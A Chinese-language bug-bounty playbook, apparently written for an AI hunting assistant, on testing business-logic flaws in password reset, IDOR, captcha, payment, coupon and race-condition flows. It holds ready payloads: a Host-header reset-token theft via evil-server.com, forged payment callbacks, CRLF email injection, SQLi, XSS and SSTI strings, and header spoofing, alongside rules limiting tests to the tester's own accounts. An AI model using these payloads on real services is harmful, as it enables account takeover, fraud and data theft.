# 业务逻辑漏洞（Business Logic）

> 程序按预期工作，但「预期本身不对」。不是注入、不是 RCE，没有固定 payload，靠的是**流程理解 + 篡改 + 重放**。很难被 WAF 检测，大厂因业务复杂而高频暴露；涉及资金/身份/越权时是赏金最高的类别之一。本 playbook 覆盖：密码重置 / 支付与优惠券 / 验证码 / 越权（IDOR）/ 竞态条件。

**取材来源**（本文件内容改编自，非整库复制）：
- [MyuriKanao/src-hunter-skill](https://github.com/MyuriKanao/src-hunter-skill)（00-index / 11-business-logic）
- [elementalsouls/Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter)
- [SnailSploit/Claude-Red](https://github.com/SnailSploit/Claude-Red)
- 权威公开源：OWASP WSTG-BUSL / PortSwigger Web Security Academy（business logic track）/ HackTricks / [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)（Account Takeover / Type Juggling / Insecure Randomness 章节）

---

## 1. 触发信号

- **密码重置**：`/reset` `/forgot` `/findpwd` `/sms`；多步骤流程；验证码/ token 回显、可重放、与用户解绑。
- **越权**：`/user/{id}` `/order/{id}`；改 ID 后仍 200 且返回他人数据；Header/Cookie 直接当身份（`X-User-Role` `role=admin`）。
- **支付/优惠券**：`/order/create` `/pay` `/checkout` `/coupon`；客户端提交 `price`/`amount` 且服务端不重算；回调无签名校验。
- **验证码**：`/sendSms` `/captcha` `/verify`；4–6 位纯数字 + 无频率限制；`status` 字段控制下一步。
- **竞态**：优惠券/余额/邀请/限购等「先检查后使用」（TOCTOU）的一次性操作。

## 2. 高频入口点（按 WooYun 8,292 案例归类，见 src-hunter logic-flaws/00-index.md §2）

| 类型 | 入口特征 | 关键参数 |
|---|---|---|
| 密码重置 | `/reset` `/forgot` `/findpwd` `/sms` | `phone` `username` `code` `token` `step` |
| 越权 | `/user/{id}` `/order/{id}` | `id` `uid` `oid` `addrid` `hotelid` |
| 角色/提权 | `/role` `/permission` `/profile` | `role` `aid` `isAdmin` `level` |
| 支付/订单 | `/order/create` `/pay` `/checkout` | `price` `amount` `total` `count` `couponCode` |
| 验证码 | `/sendSms` `/captcha` `/verify` | `code` `captcha` `smsCode` |
| 优惠券/积分 | `/coupon` `/exchange` `/redeem` | `code` `couponId` `points` |

**URL 特征**（Claude-BugHunter hunt-business-logic）：`/checkout` `/order` `/subscribe` `/payment` `/verify` `/confirm` `/callback` `/webhook`，以及误公开的 `/internal` `/employee` `/staff` `/admin`。

## 3. 探测顺序（从最无害 → 最有杀伤力）

1. **密码重置 4 模式**（来自 WooYun 22 案例，见 §4.1）：先抓发送验证码的响应搜 `verifyCode`/`smsCode`/`code`/`captcha`；再用自己的码去验证他人；再试流程跳跃；最后试凭证参数可控。**始终只重置自己的两个测试账号**。
2. **越权（IDOR）**：用账号 A 记下资源 ID，用账号 B 重发同一请求把 ID 换成 A 的，200 + 返回 A 数据 = 水平越权；注册普通+管理员两账号，用普通 token 直调管理接口 = 垂直越权。工具 Burp `Autorize` 插件自动比较两个 session。
3. **验证码绕过**：连续失败 5 次看图是否不变（固定值可爆破）；测删除/空/null 验证码字段；测万能码 `0000`/`1234`/`8888`。
4. **支付/优惠券**：每个金额值都试（`0`/`0.01`/`-100`/`1e-10`/`"0.01"`/`null`/`{"$gt":0}`/`[299,0.01]`）；数量负数/0/溢出；优惠券叠加/负折扣；重放支付回调。
5. **竞态**：并发 50–100 次同一 coupon/提现/注册，验证是否多次生效。
6. **最小证据**：1–3 条样本即止，全部脱敏，不实际下单实物/激活卡券/重置真实用户。

## 4. Payload 区（每条标注出处）

### 4.1 密码重置 4 模式 `[本地 src-hunter logic-flaws/00-index.md §3.1]`

**模式 A：验证码回显在响应**

```http
POST /api/sendSmsCode HTTP/1.1
phone=13888888888
→ 响应：{"code":0,"data":{"verifyCode":"123456"}}
```

**模式 B：验证码与用户解绑**——用自己手机收码，把 `phone` 改成受害者提交，码仍通过。案例：某记账 APP（影响 8000W 用户）。

**模式 C：流程跳跃**——正常 4 步走完一次记录每步 URL，直接发起第 3 步请求看是否需要前置 token。案例：某户外用品商城（wooyun-2014-054890）。

**模式 D：凭证参数可控**

```http
POST /resetPassword HTTP/1.1
username=victim&newPassword=hacked123
```

**Host 头注入窃取重置链接** `[本地 src-hunter 11-business-logic.md]`

```http
POST /api/password/reset HTTP/1.1
Host: evil-server.com
X-Forwarded-Host: evil-server.com
{"email": "victim@target.com"}
→ 受害者收到的重置链接变为 https://evil-server.com/reset?token=abc123
```

**重置令牌弱随机**——收集多个 token 分析规律（时间戳+用户名、`md5(timestamp_email)`）可预测。`[本地 src-hunter 11-business-logic.md]`

**邮箱字段参数污染劫持（重置链接/验证码改投）** `[本地 src-vuln-hunter header-ip-bypass]`——目标把邮件发给「服务端解析出的第一个/最后一个地址」，而校验用的是另一个：

```text
email=victim@xyz.tld&email=hacker@xyz.tld          # 双参数，看谁收到
email=victim@xyz.tld%0a%0dcc:hacker@xyz.tld        # CRLF 注入抄送
email=victim@xyz.tld|hacker@xyz.tld               # 管道拼接（部分邮件库按别名解析）
{"email":["victim@xyz.tld","hacker@xyz.tld"]}      # 数组形态，框架取首/取末不一致
email=victim@xyz.tld,hacker@xyz.tld               # 逗号分隔
```

- 判据：**用自己两个邮箱**（A=账号邮箱，B=攻击者邮箱）验证 —— 校验落在 A、邮件落到 B，即为「令牌改投」类逻辑缺陷。
- 危害定级看「能否拿到别人的重置令牌」：只做到「能多发一封给我自己」= 低危；能让我收到他人账号的重置链接 = 账号接管。
- 严禁对真实用户邮箱做此事；用自己的两个邮箱做双向对照即可完成证明。

### 4.2 越权（IDOR）`[本地 src-hunter logic-flaws/00-index.md §3.2 / 11-business-logic.md]`

**水平越权**：`GET /api/address/edit/?addid=100001`（A）→ 改成 `100002`（B）→ 200 + B 数据 = IDOR。

**垂直越权**：`POST /updateUser` 改 `user.aid=3`（普通）→ `user.aid=1`（超管）。枚举角色：`1=超管, 2=管理员, 3=普通用户`。

**Header/Cookie 注入越权**：

```
X-User-Role: admin
X-User-Id: 1
X-Original-User: admin
X-Forwarded-User: admin
Cookie: role=admin; isAdmin=1; userId=1
```

**IDOR 测试矩阵**：

| 操作 | 探针 | 风险 |
|---|---|---|
| 读 | 改 ID 查他人资源 | 中/高 |
| 改 | 改 ID 改他人资源 | 高 |
| 删 | 改 ID 删他人资源 | 严重（不可逆，禁实测删除！） |
| 创建 | 改 owner 字段 | 高 |

**参数污染/编码绕过** `[本地 src-hunter 11-business-logic.md]`：双参数 `user_id=1001&user_id=1002`、JSON 键覆盖 `{"user_id":1001,"user_id":1002}`、数组 `user_id[]=1001&user_id[]=1002`；Base64 `MTAwMQ==`、Hex `0x3E9`、负数 `-1`、溢出 `2147483647`。

### 4.3 验证码绕过（20 案例）`[本地 src-hunter logic-flaws/00-index.md §3.3 / 11-business-logic.md]`

- **不刷新/可重用**：连续失败 5 次验证码图不变 → 固定值爆破密码。
- **4–6 位纯数字 + 无频率限制**：Burp Intruder 100 线程爆破（某品牌商城 5 位码 30 秒爆完）。
- **客户端验证/响应篡改**：Burp 拦响应把 `{"status":"0","msg":"验证码错误"}` 改成 `{"status":"1","msg":"成功"}`，SPA 进入下一步。案例：健一网（wooyun-2015-0139590）。
- **删除/空/null 参数**：`{"username":"admin","password":"pass"}` 去掉 `captcha`；或 `captcha":""`、`captcha":null`。
  - ⚠️ **注意前置状态**：空/null 是否真的绕过，**取决于会话里有没有验证码**。实测（2026-10）某后台：验证码在**请求验证码图片**（`admin_code.php`）时才写入 session，未请求图片的会话**整个校验被跳过** —— 空值放行。而**浏览器打开登录页会自动加载验证码图**，同一个 payload 在浏览器里就返回「验证码不正确」。→ **必须用 curl/Repeater 构造"不加载验证码图"的会话**，且 GET 登录页时**不带任何 Cookie**（否则复用旧会话，里面已有验证码）。
  - 对应修复判据：校验必须是"**未加载验证码 = 校验失败**"，而不是"未加载 = 跳过"。
- **万能码**：`0000` `1111` `1234` `8888` `9999` `6666` `000000` `123456`；调试后门 `{"debug":true}` `{"code":"master_code"}`。
- **响应泄露**：响应体 `{"captcha":"8462"}`、响应头 `X-Captcha-Code: 8462`、`Set-Cookie: captcha=ODQ2Mg==`（base64）。

**短信验证码/发送接口专项** `[本地 src-vuln-hunter auth-bypass-payloads]`（判断点在「手机号归一化」与「校验与会话绑定」两处）：

| 手法 | 载荷形态 | 命中的含义 |
|---|---|---|
| 双发（一码两机） | `phone=A,B` / `phone[]=A&phone[]=B` / `mobile=A;B` | 分隔符未过滤 → 两个号收同一码，可拿自己号收码登他人号 |
| 逐位 URL 编码 | `17699999999` → `%31%37699999999` | 编码差异让风控认成不同号，绕过发送次数限制 |
| 前后缀变体 | ` 138…` / `86 138…` / `086…` / `0086…` / `+86 138…` / `0 138…` / `\r138…` / `\n138…` | 同一手机号被算成不同 key → 绕过频率限制 |
| 超长截断 | `138888888889`（12 位） | 网关取前 11 位，校验用全串 → 限量绕过/校验错位 |
| 参数叠加 | `phone=A&phone=B`（同名参数两份） | 后端取第一个发码、取最后一个校验，或反之 |
| 固定码试探 | `888888` `000000` `123456` `111111` | 测试环境遗留后门码 |
| 范围收窄爆破 | 6 位码按已知前缀收窄（如 `540000-542000`） | 配合「无次数限制」才成立，注意速率纪律 |
| 码与会话解绑 | 自己号收码 → 换 `phone` 为受害者号提交 | 校验只看码不看号 = 任意账号接管 |

- **判据**：必须出现「我控制的两个号之间」的行为差异（一码两机 / 码错号对仍通过），单次「发送成功」不算。
- **纪律**：短信轰炸类只发 3–5 条证明无限制即停，不刷量（视为资损与骚扰）。

### 4.4 支付 / 优惠券（9 案例）`[本地 src-hunter logic-flaws/00-index.md §3.4 / Claude-Red offensive-business-logic]`

**价格篡改**（每个值都试）：

```http
POST /order/create HTTP/1.1
{"productId":"12345","quantity":1,"price":0.01}
```

```
price = 0 / 0.01 / -100 / 1e-10 / "0.01"(字符串) / null / {"$gt":0}(MongoDB注入) / [299,0.01](数组)
```

**数量篡改**：`count = -1`（负→退款反向触发）/ `0`（免费下单）/ `9999999999`（整数溢出）。

**货币混淆** `[Claude-Red offensive-business-logic]`：`{"amount":100,"currency":"JPY"}` 用 100 日元买 100 美元商品；`VND`/`BTC` 同理——找缺失的货币归一化。

**优惠券滥用/叠加**：

```http
POST /api/cart/coupon { "code": "SAVE50" }    # 重复应用是否叠加？
POST /api/cart/coupon { "code": "save50" }    # 大小写变体另算一次？
POST /api/cart/coupon { "code": "SAVE50 " }   # 空白变体？
POST /api/admin/coupon { "code": "X", "percent": -50 }   # 负折扣（若 admin 可达）
```

组合满减订单后取消 A 商品 → 以极低价购得 B 商品（src-hunter 案例）。

**重放支付回调**：

```http
POST /pay/notify
sign=xxx&order_id=123&status=success&amount=100
```

同一 sign 重放 → 若服务端不查 order 状态，可能多次发货。伪造回调 `[Claude-BugHunter hunt-business-logic]`：

```bash
curl -X POST https://target.com/payment/callback \
  -d '{"status":"success","amount":"0.01","order_id":"12345","transaction_id":"fake-txn"}'
```

**参数污染**：`POST /order/create?price=299.00&price=0.01` 或 body `price[]=299.00&price[]=0.01`。

**支付 24 个测试点（按「位置 / 怎么改 / 什么算成立」过一遍）** `[本地 src-vuln-hunter logic-payment §1]`：

| # | 测试点 | 改哪里 | 成立判据 |
|---|---|---|---|
| 1 | 直接改金额 | `price` / `paynum` / `total` → 1、0、负数 | 按改后金额生成订单且支付成功 |
| 2 | 低价包替换高价包 | 用便宜商品的整包替换贵商品的购买包 | 便宜价买到贵商品 |
| 3 | 连续返回包篡改 | 提交订单的**响应包**里所有金额改 1.00，后续返回包同样改 | 1 元支付成功 |
| 4 | 修改支付状态 | 结果字段 0/1 互改；或已支付订单的成功包替换到未支付订单 | 订单变已支付 |
| 5 | 订单号替换 | 付款请求里 B 单（100 元）的单号改成 A 单（10 元） | 10 元买 100 元商品 |
| 6 | 修改数量 | `qty`/`num`/`count` → 10 / -1 / 0 / 0.5 | 总价随乘积变化，出现 0 元或负金额 |
| 7 | 整数溢出 | `2147483647`→`2147483648`；或按 `2147483647/单价+1` 算数量让总额回绕成小正数 | 生成异常低价订单 |
| 8 | 四舍五入（双向） | 充值 `0.019`（第三方扣 0.01、系统入账 0.02）；**充值方向正常就立刻换提现方向**（提现 1 元改 1.005） | 每一笔差一分，可批量 |
| 9 | 最小/最大面额 | 别只试 0.01（可能低于下限直接失败）；试 1 元 + 大额积分参数 | 低价买到大额 |
| 10 | 支付类型 fuzz | `type=0`（常见测试遗留免支付值）/`test`/`test01`/`000000` | 不付款订单变成功 |
| 11 | 订单越权完成 | `PUT /orders/{orderNo}/finish` 直接打未支付订单 | 交易直接完成 |
| 12 | 越权支付 | 支付包中 `ID`/`username` 换成他人 | 花他人钱包付自己的单 |
| 13 | 首单优惠重购 | 同一包重放；多设备多渠道（微信+支付宝）同时提交优惠订单；并发产生多笔优惠单 | 重复享受首单优惠 |
| 14 | 重复支付/退款 | 成功回调重放；同一订单多次退款（可并发） | 重复到账 / 多倍退款 |
| 15 | 试用商品滥用 | 试用卡下单包重复提交后全退 → 退回多张；试用接口参数改成购买接口、金额绑 0 | 无限试用 / 时长累加 |
| 16 | 拆分购买 | `day=30`(30 元) 改 `day=1`(1 元) | 绕过最低消费 |
| 17 | 修改赠送内容 | `freeday` / `allday` 单独改大 | 赠送时长按改后值到账 |
| 18 | 修改运费 | `yunfei` 改 0；运费 type 换成包邮值 | 运费减免 |
| 19 | 正负叠加 | 购物车 A(+18) + B(-17)，总额=1（**等式成立才过校验**，直接改总额会报错） | 1 元买两件 |
| 20 | 折扣修改 | 7 折改 1 折，总价同步改小 | 绕过总价校验 |
| 21 | 遍历隐藏商品 | `goods_id` 大范围遍历找内购价/下架/测试商品，后续包全改 | 内购价下单成功 |
| 22 | 双价格校验缺失 | `price` 与 `reallyPrice` 两个字段（后端只校验相等就一起改） | 低价生成支付码 |
| 23 | 参数复制 | 只有一套商品参数时手动多粘几套 | 付一件钱收多件 |
| 24 | 库存占用 | 大数量下单不支付，平台不自动取消 | 他人无法购买（可用性影响，慎测） |

> **作恶门控（本表有真实资损风险，逐条守）**：#13（首单优惠重购）、#14（重复退款）、#15（试用滥用）、#24（库存占用）会产生真实资损或影响他人可用性——只用**自己注册的测试账号**、**最小面额/最小数量**，一次为限，验证后立即取消订单或退款，并在报告痕迹清单里登记时间与单号。不得对真实用户订单做任何改动（#12 越权支付只用自己的两个账号互相验证）。
>
> **报告要点**：录屏「改包 → 金额变化 → 支付成功 → 实际到账/发货」全链；小额验证后主动联系客服取消订单，并说明未造成实际损失。#24 属可用性影响，只做一次且立即取消。

### 4.5 竞态条件（race / TOCTOU）`[本地 src-hunter logic-flaws/00-index.md §3.5 / 11-business-logic.md / Claude-BugHunter hunt-business-logic]`

| 场景 | 探针 |
|---|---|
| 优惠券双花 | 并发 50 次同一 coupon code |
| 余额超扣 | 并发提现/转账，余额 100 每次提 100 |
| 邀请奖励刷量 | 并发注册新用户 + 邀请码 |
| 验证码爆破 | 并发提交不同 code |
| 限购抢购 | 并发下单 |
| 唯一性破坏 | 并发注册同一用户名（`existsByUsername` 后再 insert） |

工具：Burp Intruder（"Send N requests in parallel"）、Turbo Intruder（精确并发，`gate` 机制确保同发）、自写 Python `threading`/`asyncio`/Go goroutine。Turbo Intruder 模板 `[本地 src-hunter 11-business-logic.md]`：

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=100,
                           pipeline=True)
    for i in range(50):
        engine.queue(target.req, gate="race1")
    engine.openGate("race1")
```

### 4.6 Bypass 矩阵 `[本地 src-hunter logic-flaws/00-index.md §4 / Claude-Red]`

| 拦截 | 绕过 |
|---|---|
| 单 IP 频率限制 | 多 IP / 代理池 / `X-Forwarded-For` 注入 |
| 同一手机号频率 | 号码后加点 `13888888888.` / `+8613888888888` / `013888888888` |
| Token 一次性 | 抓发包前后 token，看是否真的失效 |
| 单 IP 限速（Claude-Red） | 轮换 `X-Forwarded-For` `X-Real-IP` `True-Client-IP` `CF-Connecting-IP` |
| 验证码图形 | 调验证码识别 API（仅自测合规情况下） |
| IP 限速 + HTTP/2 | 单连接多路复用并发绕过连接数限制 `[本地 src-hunter 11-business-logic.md]` |

### 4.7 账号接管（ATO）扩展手法 `[PayloadsAllTheThings Account Takeover 章节]`

补 §4.1 密码重置 4 模式之外的 ATO 面（全部只用自己的两个测试账号验证）：

| # | 手法 | 操作 |
|---|---|---|
| 1 | **重置 token 泄露在 Referer** | 请求重置 → 点开邮件链接**不改密** → 页面上点任意外链 → 抓包看 Referer 是否带 token |
| 2 | **email 参数污染** | `email=victim@mail.com&email=hacker@mail.com`；`{"email":["victim@mail.com","hacker@mail.com"]}`；`email=victim@mail.com%0A%0Dcc:hacker@mail.com`（CRLF 加抄送）；分隔符变体 `,` `%20` `\|` |
| 3 | **token 回显在响应** | 触发重置后检查响应体/头里的 `resetToken`，直接拿去拼 `/password/reset?resetToken=...&email=...` |
| 4 | **用户名碰撞**（CVE-2020-7245，CTFd 实例） | 注册 `"admin "`（带尾随空格）的同名账号 → 请求重置 → 用发给自己的 token 改掉 `admin` 的密码 |
| 5 | **Unicode 归一化 ATO** | 受害者 `demo@gmail.com`，注册 `demⓞ@gmail.com`；大小写映射/归一化时两账号被等同。用 [unisub](https://github.com/tomnomnom/hacks/tree/master/unisub) / [Unicode pentester cheatsheet](https://gosecure.github.io/unicode-pentester-cheatsheet/) 找可转换同形字符 |
| 6 | **经其他漏洞链 ATO** | XSS 偷 session cookie（子域 Cookie 打父域）/ HTTP 走私改写受害者请求 / CSRF 改邮箱 / JWT 换 userID——各自回对应 playbook，ATO 是影响升级话术 |

**重置 token 可预测性工具**（配合 §4.1「重置令牌弱随机」）`[PayloadsAllTheThings Insecure Randomness]`：

- **UUID v1 含时间+MAC**：`guidtool -i <uuid>` 直接读出时间戳与 MAC——token 用 UUIDv1 = 可预测，`guidtool <uuid> -t '2021-11-17 18:03:17' -p 10000` 可按时间窗枚举碰撞
- **时间种子**：RNG 用 `int(time.time())` 做种 → 已知触发时刻即可本地重放生成同序列
- **Mongo ObjectId**：内嵌时间戳，多 token 对比推生成频率与规律
- 判断标准：token 形态（纯数字/<6 位短串/timestamp 拼接/md5(可预测字段)）→ 对应预测路径；强随机（≥128bit 无规律）则此项 N/A

### 4.8 PHP 弱类型比较（Type Juggling）`[PayloadsAllTheThings Type Juggling 章节]`

PHP `==` 松散比较下攻击者可控一侧可碰撞出 true（PHP 8 已修大多数，老系统仍高频）：

```php
'123a' == 123      'abc' == 0      '' == 0 == false == NULL
'0x1234Ab' == '1193131'          // 仅 PHP 5
var_dump(sha1([]));  // NULL —— md5([]) 同理，数组传入哈希函数返回 NULL
```

**魔法哈希**（`0e` 开头全数字 = 科学计数法 0，两串任意"0e"哈希相等）`[PayloadsAllTheThings，逐字摘录]`：

| 哈希 | 魔法输入 | 魔法哈希 |
|---|---|---|
| MD5 | `240610708` | `0e462097431906509019562988736854` |
| MD5 | `QNKCDZO` | `0e830400451993494058024219903391` |
| SHA1 | `10932435112` | `0e07766915004133176347055865026311692244` |
| SHA-256 | `34250003024812` | `0e46289032038065916139621039085883773413820991920706299695051332` |

利用套路（目标：`if ($cookie['hmac'] != $hash)` 松散比较）：`$hmac` 填 `"0"`，爆破 `$expiration` 时间戳直到 `hash_hmac` 输出 `0e` 全数字（示例：`1539805986 → 0e772967136366835494939987377058`）`[PayloadsAllTheThings]`。

**测试入口**：登录/校验接口报错含 PHP；密码/哈希比较处送 `"0"`、数组、`0e` 串看是否放行。

### 4.9 邮箱字段 `@` 前多型注入 `[本地 src-vuln-hunter header-ip-bypass]`

邮箱输入框的 `@` 前段常被当成「普通字符串」处理：正则校验只看整体像不像邮箱，之后却把前段拼进 SQL / HTML / 模板 / SSRF / 邮件头。**一个字段能同时打五类洞**，是低竞争高回报的点（注册、找回密码、邀请、订阅、发票邮箱都算）。

```text
SQLi:  "a'-IF(LENGTH(database())=10,SLEEP(7),0)or'1'='1"@a.com
XSS:   "<script>alert(0)</script>"@example.com
SSTI:  "<%= 7*7 %>"@example.com        # Java/Velocity 类；Python 换成 {{7*7}}
SSRF:  john.doe@[127.0.0.1]            # 方括号 IP 字面量，被当成「域」去解析时才成立
头注入: "%0d%0aContent-Length:%200%0d%0a%0d%0a"@example.com
```

- **判据按类分别走**：SQLi 看延时/布尔差异（见 `sqli.md` §6）；XSS 看 `@` 前段是否原样进入 HTML 上下文（见 `xss.md`）；SSTI 看是否算出独立结果（见 `ssti.md` §6）；SSRF 看服务端是否真的去解析/请求（见 `ssrf.md`，注意「解析域名」≠「发起请求」）。
- **最容易误判的是 SSRF**：`@[127.0.0.1]` 只证明「解析被接受」，必须看到服务端对该地址发起连接（dnslog/内网回显）才算。
- **纪律**：注入串只发到「自己的测试账号 + 自己的邮箱域」；不得用真实用户邮箱做测试，避免把重置邮件打到他人信箱。

## 5. 工具用法

```bash
# 越权自动对比（Burp 插件 Autorize）
# 竞态并发
# 参数爆破：ffuf 或 Burp Intruder（100 线程验证码爆破仅自测账号）

# 价格字段 fuzz（自测账号，单请求逐个值）
for v in 0 0.01 -100 1e-10 "0.01" null '{"$gt":0}' '[299,0.01]'; do
  curl -s -X POST "https://target/api/order/create" \
    -H "Content-Type: application/json" -H "Authorization: Bearer $T" \
    -d "{\"productId\":\"X\",\"quantity\":1,\"price\":$v}";
done

# 竞态（50 并发）
seq 1 50 | xargs -P 50 -I{} curl -s -X POST "https://target/api/coupon/claim" \
  -H "Authorization: Bearer $T" -d '{"coupon_id":"C001"}' -o /dev/null -w "%{http_code}\n"
```

> 纪律：越权用 `Autorize` 先自动比对再手工复现；竞态控制在 50–100 并发（1000+ rps 视为 DoS）；金额篡改演示到「订单生成 + 金额异常」即停，不进入支付链路。

## 6. 证据要求

**「已确认」必须满足**：越权需 A/B 两个受控账号 + 200 返回对方数据（最后仅用 1 个随机 ID 证明可遍历性）；价格篡改需「服务端响应订单总额 = 篡改值 + 支付页截图」（不实际支付）；竞态需「限领 1 张实领多张」或余额多次变化。

**越权 PoC 模板** `[本地 src-hunter logic-flaws/00-index.md §7.2]`：

```markdown
## Step 1：A 查询自己订单（基线）
GET /api/orders/100  Authorization: A_token  → 200，返回 A 的订单
## Step 2：A 查询 B 的订单（漏洞证明）
GET /api/orders/200  Authorization: A_token  → 200，返回 B 的订单内容
## Step 3：用陌生 user_id=99999 证明可遍历（仅取 1 条，已脱敏）
```

**CVSS 参考** `[本地 src-hunter logic-flaws/00-index.md §7.4]`：

```
垂直越权→提权 admin      AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H = 8.8
水平越权→读他人 PII      AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N = 6.5
密码重置接管             AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N = 9.1
价格篡改 0.01            AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N = 6.5（按业务影响升降）
验证码爆破登录           AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N = 9.1
```

## 7. 合规边界 / 不要做的事

- **禁**：用支付篡改实际下单实物商品（即使 0.01 元）。改用测试环境、数字商品（不激活）、或演示到「订单生成 + 金额异常」即停。
- **禁**：批量 IDOR 拖库。最多 1–3 条样本，且全部脱敏。
- **禁**：用密码重置漏洞重置真实用户密码。重置自己的两个测试账号即可。
- **禁**：用越权账号执行写/删/改操作，只读证明；**严禁实测删除他人数据**。
- **禁**：撞库使用 SRC 平台之外的真实数据库；竞态发起 1000+ rps。
- **脱敏**：报告不含他人 PII 原文/订单号/手机号/地址（只留前 2 + 后 2 字符）；不用真实第三方账号测到数据后继续。
- **报告必含**：意图流程 vs 实际流程的对比、每执行一次的资金损失量化、以及正确修复层（状态机校验而非仅输入校验）`[Claude-Red offensive-business-logic]`。
